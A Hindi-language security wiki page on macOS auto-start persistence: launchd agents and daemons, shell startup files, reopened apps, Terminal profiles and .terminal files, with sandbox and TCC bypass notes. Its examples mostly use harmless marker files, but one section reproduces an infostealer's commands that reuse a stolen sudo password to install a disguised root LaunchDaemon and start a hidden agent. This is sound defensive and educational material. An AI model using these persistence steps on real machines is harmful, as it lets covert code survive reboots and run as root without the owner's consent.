# <span class="translation-source-anchor" id="macos-auto-start"></span>macOS ऑटो स्टार्ट

{{#include ../banners/hacktricks-training.md}}

यह अनुभाग ब्लॉग श्रृंखला [**पुराने अच्छे LaunchAgents से आगे**](https://theevilbit.github.io/beyond/) पर काफी हद तक आधारित है। इसका उद्देश्य उन स्थानों की पहचान करना है जहाँ फ़ाइल लिखने से बाद में कोड निष्पादन हो सकता है, निष्पादन शुरू करने वाली घटना क्या है, और इसके लिए किन अनुमतियों की आवश्यकता है। किसी स्थान का मौजूद होना इस बात का प्रमाण नहीं है कि वह तंत्र सक्षम है। नीचे दिए गए स्थानीय परीक्षण macOS 26.5.2 (5 अक्टूबर 2026) पर किए गए थे; वे macOS के हर रिलीज़ में व्यवहार की पुष्टि नहीं करते।

> [!NOTE]
> “लिखने से सक्रिय” होने का हमेशा यह अर्थ नहीं होता कि “लिखने के तुरंत बाद चलता है।” कुछ स्थानों को केवल लॉगिन पर, किसी विशिष्ट ऐप्लिकेशन के शुरू होने पर या उपयोगकर्ता द्वारा कोई कार्रवाई करने पर पढ़ा जाता है। पहले से कॉन्फ़िगर किए गए जॉब के भीतर पेलोड लिखने की अनुमति, नया जॉब पंजीकृत करने की अनुमति से अलग है। किसी तकनीक पर भरोसा करने से पहले उसका परीक्षण किसी अस्थायी खाते या वर्चुअल मशीन में करें।

## <span class="translation-source-anchor" id="sandbox-bypass"></span>सैंडबॉक्स बायपास

> [!TIP]
> यहाँ आपको **सैंडबॉक्स बायपास** के लिए उपयोगी शुरुआती स्थान मिलेंगे, जिनकी मदद से आप बस **किसी फ़ाइल में लिखकर** और किसी बहुत **आम** **कार्रवाई** का **इंतज़ार** करके कुछ निष्पादित कर सकते हैं, एक निर्धारित **समयावधि** या ऐसी **कार्रवाई** का इंतज़ार करके जिसे आप आमतौर पर रूट अनुमतियों के बिना सैंडबॉक्स के भीतर से कर सकते हैं।

### launchd

- सैंडबॉक्स बायपास के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>स्थान

- **`/Library/LaunchAgents`**
  - **ट्रिगर**: उपयोगकर्ता लॉगिन (या स्पष्ट पंजीकरण)
  - रूट आवश्यक
- **`/Library/LaunchDaemons`**
  - **ट्रिगर**: सिस्टम बूट (या स्पष्ट पंजीकरण)
  - रूट आवश्यक
- **`/System/Library/LaunchAgents`**
  - **ट्रिगर**: उपयोगकर्ता लॉगिन; Apple का संरक्षित सिस्टम स्थान
- **`/System/Library/LaunchDaemons`**
  - **ट्रिगर**: सिस्टम बूट; Apple का संरक्षित सिस्टम स्थान
- **`~/Library/LaunchAgents`**
  - **ट्रिगर**: दोबारा लॉगिन

`~/Library/LaunchDaemons` नाम का कोई स्थान नहीं है जिसे `launchd` स्कैन करता हो। प्रति-उपयोगकर्ता जॉब `~/Library/LaunchAgents` में होने चाहिए; सिस्टम डेमन डायरेक्टरी `/Library/LaunchDaemons` है। स्कैन किए जाने वाले स्थानों का विवरण [Apple की launchd स्टार्टअप गाइड](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) में दिया गया है।

> [!TIP]
> एक दिलचस्प तथ्य यह है कि **`launchd`** में Mach-O सेक्शन `__Text.__config` में एक एम्बेडेड प्रॉपर्टी लिस्ट होती है, जिसमें अन्य प्रसिद्ध सेवाएँ शामिल हैं जिन्हें launchd को शुरू करना होता है। इसके अलावा, इन सेवाओं में `RequireSuccess`, `RequireRun` और `RebootOnSuccess` हो सकते हैं, जिनका अर्थ है कि उन्हें चलना और सफलतापूर्वक पूरा होना आवश्यक है।
>
> बेशक, कोड साइनिंग के कारण इसे संशोधित नहीं किया जा सकता।

#### <span class="translation-source-anchor" id="description--exploitation"></span>विवरण और एक्सप्लॉइटेशन

**`launchd`** OX S कर्नेल द्वारा स्टार्टअप पर निष्पादित **पहली** **प्रक्रिया** है और शटडाउन के समय समाप्त होने वाली आखिरी प्रक्रिया है। इसका **PID 1** हमेशा होना चाहिए। यह प्रक्रिया निम्न स्थानों में मौजूद **ASEP** **प्लिस्ट** में निर्दिष्ट कॉन्फ़िगरेशन को **पढ़ेगी और निष्पादित करेगी** ]:

- `/Library/LaunchAgents`: एडमिन द्वारा इंस्टॉल किए गए प्रति-उपयोगकर्ता एजेंट
- `/Library/LaunchDaemons`: एडमिन द्वारा इंस्टॉल किए गए सिस्टम-व्यापी डेमन
- `/System/Library/LaunchAgents`: Apple द्वारा उपलब्ध कराए गए प्रति-उपयोगकर्ता एजेंट।
- `/System/Library/LaunchDaemons`: Apple द्वारा उपलब्ध कराए गए सिस्टम-व्यापी डेमन।

जब कोई उपयोगकर्ता लॉग इन करता है, तो `launchd` उस उपयोगकर्ता की अनुमतियों के साथ उसके `~/Library/LaunchAgents` में मौजूद प्लिस्ट लोड करता है। जॉब उनकी कुंजियों के अनुसार शुरू होते हैं; केवल प्लिस्ट लोड होने का अर्थ यह नहीं है कि प्रक्रिया तुरंत निष्पादित होगी।

**एजेंट और डेमन के बीच मुख्य अंतर यह है कि एजेंट उपयोगकर्ता के लॉग इन करने पर लोड होते हैं और डेमन सिस्टम स्टार्टअप पर लोड होते हैं** (क्योंकि ssh जैसी सेवाएँ हैं जिन्हें किसी भी उपयोगकर्ता के सिस्टम तक पहुँचने से पहले निष्पादित होना पड़ता है)। एजेंट GUI का उपयोग कर सकते हैं, जबकि डेमन को बैकग्राउंड में चलना होता है।

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

हर `ProgramArguments` तत्व एक अलग आर्ग्युमेंट होता है; `launchd` किसी एक स्ट्रिंग को शेल कमांड के रूप में पार्स नहीं करता। ऊपर दिए गए संशोधित उदाहरण की सिंटैक्स जाँच, उसे लोड किए बिना, `plutil -lint /path/to/example.plist` का उपयोग करके की जा सकती है। `ProgramArguments`, `RunAtLoad` और `KeepAlive` के बारे में स्थानीय `man launchd.plist` प्रविष्टि देखें।

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>मौजूदा जॉब में फ़ाइल-इवेंट ट्रिगर

कोई **पहले से लोड किया गया** एजेंट या डेमन, किसी निर्दिष्ट पथ में बदलाव होने पर शुरू होने के लिए `WatchPaths` का उपयोग कर सकता है। `QueueDirectories` तब जॉब शुरू करता है जब कोई डायरेक्टरी खाली न हो; `StartOnMount` वॉल्यूम माउंट होने पर शुरू करता है। [Apple की launchd गाइड](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) में `WatchPaths` और `QueueDirectories` के उदाहरण शामिल हैं। निगरानी की जा रही फ़ाइल में लिखने से **पहले से कॉन्फ़िगर किया गया जॉब** ट्रिगर होता है; इससे मनमाना कोड तभी निष्पादित हो सकता है जब लिखने वाला व्यक्ति जॉब के निष्पादन योग्य, स्क्रिप्ट या जॉब द्वारा समझे जाने वाले डेटा को भी नियंत्रित कर सके। किसी स्कैन किए जाने वाले या पंजीकृत स्थान से बाहर नई प्लिस्ट लिख देने मात्र से वह लोड नहीं होती।

यह स्वयं-साफ़ होने वाला PoC एक विशिष्ट नाम वाला **अस्थायी उपयोगकर्ता एजेंट** पंजीकृत करता है, केवल अपनी निगरानी वाली फ़ाइल में बदलाव करता है और एजेंट को हटा देता है। इसे macOS 26.5.2 पर लॉग आउट किए बिना या रीस्टार्ट किए बिना सफलतापूर्वक चलाया गया:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

स्थानीय रन ने `watch fired: True` प्रिंट किया और `bootout` सफल हुआ। यहाँ `launchctl bootstrap` का उपयोग केवल अलग-थलग PoC के भीतर किया गया है; पहले से लोड जॉब के लिए इसकी **ज़रूरत** नहीं है। मौजूदा जॉब का सुरक्षित आकलन करने के लिए, उसकी प्लिस्ट और हल किए गए `ProgramArguments` पथ को पढ़ें, फिर बिना किसी बदलाव के जाँचें कि संबंधित निष्पादन योग्य फ़ाइल या इंटरप्रेट की जाने वाली फ़ाइल में लिखने की अनुमति है या नहीं।

कुछ मामलों में **उपयोगकर्ता के लॉग इन करने से पहले एजेंट को निष्पादित करना आवश्यक होता है**; इन्हें **PreLoginAgents** कहा जाता है। उदाहरण के लिए, लॉगिन के समय सहायक तकनीक उपलब्ध कराने के लिए यह उपयोगी है। ये `/Library/LaunchAgents` में भी मिल सकते हैं ([**यहाँ**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) एक उदाहरण देखें)।

> [!TIP]
> नई डेमॉन या एजेंट कॉन्फ़िगरेशन फ़ाइलें **अगले रीबूट के बाद या इसका उपयोग करके लोड होंगी** `launchctl load <target.plist>` यह **भी संभव है कि .plist फ़ाइलों को उस एक्सटेंशन के बिना लोड किया जाए** `launchctl -F <file>` (हालाँकि वे plist फ़ाइलें रीबूट के बाद अपने-आप लोड नहीं होंगी)।\
> `launchctl unload <target.plist>` का उपयोग करके **अनलोड** करना भी संभव है (इससे संदर्भित प्रक्रिया समाप्त हो जाएगी),
>
> यह **सुनिश्चित** करने के लिए कि कोई **भी चीज़** (जैसे कोई ओवरराइड) किसी **एजेंट** या **डेमन** को **चलने से रोक** **न** **रही हो**, यह चलाएँ: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

वर्तमान उपयोगकर्ता द्वारा लोड किए गए सभी एजेंट और डेमन सूचीबद्ध करें:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>दुर्भावनापूर्ण LaunchDaemon चेन का उदाहरण (पासवर्ड का पुनः उपयोग)

हाल के एक macOS जानकारी-चुराने वाले मैलवेयर ने यूज़र एजेंट और रूट LaunchDaemon बनाने के लिए **चुराए गए sudo पासवर्ड** का फिर से उपयोग किया:<sup>[[1]](#references)</sup>

- एजेंट लूप को `~/.agent` में लिखें और उसे निष्पादन योग्य बनाएँ।
- `/tmp/starter` में उस एजेंट की ओर संकेत करने वाली plist बनाएँ।
- चुराए गए पासवर्ड का `sudo -S` के साथ फिर से उपयोग करके इसे `/Library/LaunchDaemons/com.finder.helper.plist` में कॉपी करें, `root:wheel` सेट करें और `launchctl load` से लोड करें।
- आउटपुट को अलग करने के लिए `nohup ~/.agent >/dev/null 2>&1 &` के ज़रिए एजेंट को चुपचाप शुरू करें।

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> `/Library/LaunchDaemons` में रखी डेमन plist को उपयोगकर्ता का स्वामित्व देने से वह सुरक्षित नहीं हो जाती। सिस्टम जॉब के लिए `launchd` को उचित स्वामित्व और अनुमतियाँ चाहिए होती हैं और वह असुरक्षित plist को अस्वीकार कर सकता है। रूट के स्वामित्व वाला डेमन सामान्यतः रूट के रूप में चलता है, जब तक कि उसका कॉन्फ़िगरेशन किसी अन्य खाते का चयन न करे। जॉब का `UserName`, `GroupName`, स्वामित्व और `launchctl` के निदान की जाँच करें; केवल plist के मालिक के नाम से निष्पादन की पहचान का अनुमान न लगाएँ।

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>launchd के बारे में अधिक जानकारी

**`launchd`** पहला **यूज़र-मोड** प्रोसेस है, जिसे **कर्नेल** शुरू करता है। प्रोसेस का शुरू होना **सफल** होना चाहिए और वह **बंद या क्रैश नहीं हो सकता**। यह कुछ **किलिंग सिग्नलों** से भी **सुरक्षित** है।

`launchd` सबसे पहले जो काम करेगा, उनमें से एक है **डेमन** को **शुरू** करना, जैसे:

- निष्पादन के समय पर आधारित **टाइमर डेमन** :
  - macOS 26.5.2 में `com.apple.atrun.plist`, `StartInterval = 30` सेकंड के साथ `/usr/libexec/atrun` चलाती है; इसकी प्रभावी सक्षम स्थिति plist की `Disabled` कुंजी से अलग हो सकती है, क्योंकि launchd ओवरराइड अलग से रखता है।
  - `com.vix.cron.plist`, `/usr/sbin/cron` चलाती है, जबकि `/usr/lib/cron/tabs` में जॉब होते हैं। `com.apple.systemstats.daily` एक अलग शेड्यूल की गई सेवा है, cron डेमन नहीं।
- **नेटवर्क डेमॉन** जैसे:
  - `org.cups.cups-lpd`: TCP पर सुनता है (`SockType: stream`), जिसमें `SockServiceName: printer` है
    - SockServiceName या तो पोर्ट होना चाहिए या `/etc/services` की कोई सेवा
  - `com.apple.xscertd.plist`: TCP पोर्ट 1640 पर सुनता है
- **पाथ डेमॉन** जिन्हें किसी निर्दिष्ट पाथ में बदलाव होने पर चलाया जाता है:
  - `com.apple.postfix.master`: `/etc/postfix/aliases` पाथ की जाँच करता है
- **IOKit सूचना डेमॉन**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Mach पोर्ट:**
  - `com.apple.xscertd-helper.plist`: `MachServices` प्रविष्टि में `com.apple.xscertd.helper` नाम दिया गया है
- **यूज़र इवेंट एजेंट:**
  - यह पिछले वाले से अलग है। यह किसी खास इवेंट के जवाब में launchd से ऐप्स शुरू करवाता है। हालाँकि, इस मामले में शामिल मुख्य बाइनरी `launchd` नहीं, बल्कि `/usr/libexec/UserEventAgent` है। यह SIP द्वारा प्रतिबंधित फ़ोल्डर /System/Library/UserEventPlugins/ से प्लगइन लोड करता है, जहाँ हर प्लगइन अपनी इनिशियलाइज़र को `XPCEventModuleInitializer` कुंजी में बताता है, या पुराने प्लगइनों के मामले में, अपने `Info.plist` की `CFPluginFactories` डिक्शनरी में `FB86416D-6164-2070-726F-70735C216EC0` कुंजी के अंतर्गत।

### <span class="translation-source-anchor" id="shell-startup-files"></span>शेल की स्टार्टअप फ़ाइलें

लेख: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
लेख (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन आपको ऐसा ऐप ढूँढ़ना होगा जिसमें TCC बायपास हो और जो इन फ़ाइलों को लोड करने वाला शेल चलाए

#### <span class="translation-source-anchor" id="locations-1"></span>स्थान

- **`~/.zshenv`** (या इसका नया, कंपाइल किया हुआ संस्करण **`~/.zshenv.zwc`**)
  - **ट्रिगर**: zsh का कोई भी सामान्य आह्वान, जिसमें नॉन-इंटरैक्टिव `zsh -c` भी शामिल है; `zsh -f` उपयोगकर्ता की स्टार्टअप फ़ाइलों को छोड़ देता है।
- **`~/.zshrc`**
  - **ट्रिगर**: इंटरैक्टिव zsh शुरू होता है।
- **`~/.zprofile`, `~/.zlogin`**
  - **ट्रिगर**: लॉगिन zsh शुरू होता है; ये क्रमशः `.zshrc` से पहले और बाद में पढ़ी जाती हैं।
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **ट्रिगर**: zsh के साथ टर्मिनल खोलें
  - रूट अनुमति आवश्यक
- **`~/.zlogout`**
  - **ट्रिगर**: लॉगिन zsh सामान्य रूप से बंद होता है; हर टर्मिनल या शेल के बंद होने पर नहीं।
- **`/etc/zlogout`**
  - **ट्रिगर**: zsh के साथ टर्मिनल बंद करें
  - रूट अनुमति आवश्यक
- संभवतः और जानकारी यहाँ: **`man zsh`**
- **`~/.bashrc`**
  - **ट्रिगर**: इंटरैक्टिव **गैर-लॉगिन** Bash शुरू करें। इंटरैक्टिव लॉगिन Bash इसे तभी पढ़ता है, जब कोई लॉगिन फ़ाइल स्पष्ट रूप से इसे सोर्स करे।
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **ट्रिगर**: लॉगिन Bash शुरू करें; इस क्रम में पहली पढ़ी जा सकने वाली फ़ाइल चलती है। पहले की दोनों में से कोई फ़ाइल मौजूद होने पर `~/.profile` को छोड़ दिया जाता है।
- **`/etc/profile`**
  - **ट्रिगर**: लॉगिन Bash शुरू करें; इसे बदलने के लिए रूट अनुमति आवश्यक है।
- **`~/.tcshrc`** या, यदि यह मौजूद न हो, तो **`~/.cshrc`**
  - **ट्रिगर**: `tcsh` शुरू करें, जिसमें इस Mac पर गैर-इंटरैक्टिव `tcsh -c` भी शामिल है। उपयोगकर्ता को वास्तव में `tcsh` चलाना होगा; यह macOS का डिफ़ॉल्ट शेल नहीं है।
- **`~/.login`**
  - **ट्रिगर**: rc फ़ाइल के बाद लॉगिन `tcsh` शुरू करें।
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **ट्रिगर**: xterm के साथ ट्रिगर होने की अपेक्षा है, लेकिन यह **इंस्टॉल नहीं है** और इंस्टॉल करने के बाद भी यह त्रुटि आती है: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>विवरण और शोषण

`zsh` या `bash` जैसे शेल वातावरण शुरू करने पर, **कुछ स्टार्टअप फ़ाइलें चलाई जाती हैं**। macOS में वर्तमान में `/bin/zsh` डिफ़ॉल्ट शेल है। Terminal या SSH से लॉगिन अथवा इंटरैक्टिव शेल शुरू होता है या नहीं, यह उनके कॉन्फ़िगरेशन पर निर्भर करता है; यह न मानें कि हर सत्र में ऊपर दी गई सभी फ़ाइलें चलेंगी। macOS में `bash` और `sh` भी मौजूद हैं, लेकिन उपयोग के लिए उन्हें स्पष्ट रूप से चलाना पड़ता है।<sup>[[2]](#references)</sup> [zsh स्टार्टअप फ़ाइल संदर्भ](https://zsh.sourceforge.io/Doc/Release/Files.html) में क्रम, `ZDOTDIR` ओवरराइड और `.zwc` नियम निर्दिष्ट हैं।

निम्नलिखित केवल-पठन प्रयोग में macOS 26.5.2 पर अस्थायी `ZDOTDIR` का उपयोग किया गया। यह दिखाता है कि उपयोगकर्ता की कौन-सी फ़ाइलें पढ़ी गईं; किसी वास्तविक शेल स्टार्टअप फ़ाइल में बदलाव नहीं किया गया:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

देखा गया क्रम यह था: `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`। `ZDOTDIR` को पहले से वैकल्पिक डायरेक्टरी पर सेट होना चाहिए; किसी मनमानी डायरेक्टरी में केवल फ़ाइलें लिख देना पर्याप्त नहीं है।

[Bash का स्टार्टअप संदर्भ](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) लॉगिन शेल और इंटरैक्टिव शेल में अंतर बताता है। macOS 26.5.2 की परीक्षण मशीन पर, सभी चार उपयोगकर्ता स्टार्टअप फ़ाइलों वाले अलग-थलग `HOME` से यह परिणाम मिला: `bash -c` → कोई नहीं, `bash -ic` → `.bashrc`, `bash -lc` और `bash -lic` → केवल `.bash_profile`। `.bash_profile` हटाने पर लॉगिन Bash ने `.bash_login` पढ़ी, और उसे भी हटाने पर `.profile` पढ़ी। `BASH_ENV` गैर-इंटरैक्टिव Bash को किसी फ़ाइल की ओर निर्देशित कर सकता है, लेकिन इस पर्यावरण चर को चलाने वाली प्रक्रिया में पहले से सेट होना चाहिए। लॉगिन Bash से स्पष्ट रूप से `exit` करने पर `~/.bash_logout` भी लोड हो सकती है।

स्थानीय `tcsh(1)` मैनुअल में इसका अलग स्टार्टअप क्रम दिया गया है। अस्थायी `HOME` के साथ, `/bin/tcsh -c :` ने `.tcshrc` पढ़ी, या `.tcshrc` मौजूद न होने पर `.cshrc` पढ़ी। अस्थायी लॉगिन `tcsh` ने `.tcshrc` और `.login` पढ़ी। इन जाँचों में केवल अस्थायी फ़ाइलें बनाई और हटाई गईं।

### <span class="translation-source-anchor" id="re-opened-applications"></span>फिर से खोले गए ऐप्लिकेशन

> [!CAUTION]
> बताए गए एक्सप्लॉइट को कॉन्फ़िगर करने और लॉग आउट करके फिर लॉग इन करने, या यहाँ तक कि रीबूट करने पर भी, परीक्षण के दौरान ऐप निष्पादित नहीं हुआ। ये कार्रवाइयाँ करते समय ऐप का चल रहा होना ज़रूरी हो सकता है।

**विवरण**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>स्थान

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **ट्रिगर**: रीस्टार्ट करने पर ऐप्लिकेशन फिर से खुलना

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>विवरण और एक्सप्लॉइटेशन

फिर से खोले जाने वाले सभी ऐप्लिकेशन plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup> के अंदर हैं

इसलिए, फिर से खोले जाने वाले ऐप्लिकेशन से अपना ऐप लॉन्च करवाने के लिए, आपको बस **अपने ऐप को सूची में जोड़ना** होगा।

UUID इस डायरेक्टरी की सूची देखकर या `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'` के साथ पाया जा सकता है

फिर से खोले जाने वाले ऐप्लिकेशन देखने के लिए, आप यह कर सकते हैं:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

**इस सूची में ऐप्लिकेशन जोड़ने** के लिए, आप यह इस्तेमाल कर सकते हैं:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>टर्मिनल की प्राथमिकताएँ

विवरण: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [✅](https://emojipedia.org/check-mark-button)
  - टर्मिनल को इसका उपयोग करने वाले उपयोगकर्ता की FDA अनुमतियाँ मिलती हैं

#### <span class="translation-source-anchor" id="location-1"></span>स्थान

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **ट्रिगर**: ऐसी प्रोफ़ाइल का उपयोग करके नया Terminal विंडो या टैब खोलना, जिसकी Shell सेटिंग में स्टार्टअप कमांड मौजूद हो

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>विवरण और एक्सप्लॉइटेशन

**`~/Library/Preferences`** में एप्लिकेशन की उपयोगकर्ता प्राथमिकताएँ संग्रहीत होती हैं। इनमें से कुछ प्राथमिकताओं में **अन्य एप्लिकेशन/स्क्रिप्ट चलाने** का कॉन्फ़िगरेशन हो सकता है।<sup>[[5]](#references)</sup>

उदाहरण के लिए, Terminal स्टार्टअप पर कोई कमांड चला सकता है:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

यह कॉन्फ़िगरेशन फ़ाइल **`~/Library/Preferences/com.apple.Terminal.plist`** में इस तरह दिखता है:

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

यदि संबंधित प्रोफ़ाइल में स्टार्टअप कमांड है और Terminal उस प्राथमिकता को पढ़ता है, तो उस प्रोफ़ाइल का उपयोग करने वाला नया सत्र इसे चला सकता है। [Apple की वर्तमान Terminal मार्गदर्शिका](https://support.apple.com/guide/terminal/trmlshll/mac) हर प्रोफ़ाइल के लिए **Shell → Startup** कमांड का दस्तावेज़ देती है। उस प्रोफ़ाइल का उपयोग करने वाला नया सत्र शुरू किए बिना केवल Terminal खोलना पर्याप्त नहीं है। नीचे दिए गए प्राथमिकता बदलाव शोध वाले Mac पर **नहीं** किए गए थे।

आप इसे CLI से इस तरह जोड़ सकते हैं:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Terminal स्क्रिप्ट / अन्य फ़ाइल एक्सटेंशन

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [✅](https://emojipedia.org/check-mark-button)
  - Terminal का उपयोगकर्ता की FDA अनुमतियों का उपयोग करना

#### <span class="translation-source-anchor" id="location-2"></span>स्थान

- **कहीं भी**
  - **ट्रिगर**: संबंधित `.terminal`, `.command` या `.tool` फ़ाइल खोलना

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>विवरण और शोषण

यदि कोई उपयोगकर्ता **`.terminal`** सेटिंग फ़ाइल खोलता है, तो Terminal उसकी प्रोफ़ाइल से एक सत्र बना सकता है; निष्पादन योग्य **`.command`** और **`.tool`** फ़ाइलें भी Terminal में खुल सकती हैं। यह फ़ाइल खोलने से सक्रिय होने वाला स्पष्ट ट्रिगर है, न कि केवल Terminal खोलने से होने वाला निष्पादन। विरासत में मिली TCC पहुँच Terminal को वास्तव में मिली अनुमतियों और किए जा रहे ऑपरेशन पर निर्भर करती है। नीचे दिया गया ऐतिहासिक उदाहरण शोध वाले Mac पर नहीं चलाया गया था।

इसे आज़माएँ:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

आप **`.command`** और **`.tool`** एक्सटेंशन भी इस्तेमाल कर सकते हैं। इनमें सामान्य शेल स्क्रिप्ट की सामग्री रखी जा सकती है और ये भी Terminal में खुलेंगी।

> [!CAUTION]
